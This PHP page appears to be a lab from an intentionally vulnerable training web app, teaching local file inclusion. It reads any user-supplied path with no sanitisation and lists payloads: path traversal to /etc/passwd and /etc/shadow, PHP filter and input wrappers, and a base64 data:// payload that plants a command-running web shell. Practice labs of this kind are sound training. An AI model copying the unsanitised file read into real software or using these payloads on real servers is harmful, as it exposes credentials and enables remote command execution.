<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'LFI Lab';
include '../includes/header.php';
$content=''; $file='';
if(isset($_GET['file'])){
    $file=$_GET['file'];
    // INTENTIONALLY VULNERABLE - NO PATH SANITIZATION
    $full_path = $file;
    if(file_exists($full_path)){
        $content = file_get_contents($full_path);
    } else {
        $content = "File not found: $full_path";
    }
    siem_log($conn,'CRITICAL','LFI_ATTEMPT',"LFI attempt: $file",$file);
}
?>
<div class="container">
<div class="page-title">📂 Local File Inclusion (LFI)</div>
<div class="page-desc">ID: fi-01 | CRITICAL — File parameter passed directly to file_get_contents()</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">📄 File Viewer</div>
  <form method="GET">
    <div class="form-group"><label>File Path</label><input type="text" name="file" value="<?php echo htmlspecialchars($_GET['file']??'../includes/header.php'); ?>" placeholder="Enter file path"></div>
    <button type="submit" class="btn btn-danger">📂 Read File</button>
  </form>
  <div style="margin-top:10px;display:flex;gap:8px;flex-wrap:wrap;">
    <a href="?file=../includes/db.php" class="btn btn-ghost btn-sm">Read db.php</a>
    <a href="?file=../../../../../../windows/win.ini" class="btn btn-ghost btn-sm">Windows</a>
    <a href="?file=../../../../../../etc/passwd" class="btn btn-ghost btn-sm">Linux passwd</a>
    <a href="?file=php://filter/read=convert.base64-encode/resource=../includes/db.php" class="btn btn-ghost btn-sm">PHP Wrapper</a>
  </div>
  <?php if($content): ?>
  <div class="terminal" style="margin-top:10px;max-height:400px;"><?php echo htmlspecialchars($content); ?></div>
  <?php if(strpos($content,'DB_PASS')!==false||strpos($content,'password')!==false): ?>
  <div class="flag-box">🎉 FLAG: You read sensitive file contents via LFI!</div>
  <?php endif; ?>
  <?php endif; ?>
</div>
<div class="card">
  <div class="card-title">💡 LFI Payloads</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ Payloads</div>
  <code>../../../../../../etc/passwd</code><br>
  <code>../../../../../../windows/win.ini</code><br>
  <code>../../../../../../etc/shadow</code><br>
  <code>php://filter/read=convert.base64-encode/resource=../login.php</code><br>
  <code>php://input</code> (with POST data)<br>
  <code>data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=</code>
  </div>
  <div class="hint-box hint-tip" style="margin-top:8px;"><div class="hint-title">🔧 Burp Steps</div>
  1. Intercept request<br>
  2. Send to Repeater<br>
  3. Modify file= parameter<br>
  4. Try path traversal sequences<br>
  5. Try PHP wrappers for base64 read
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
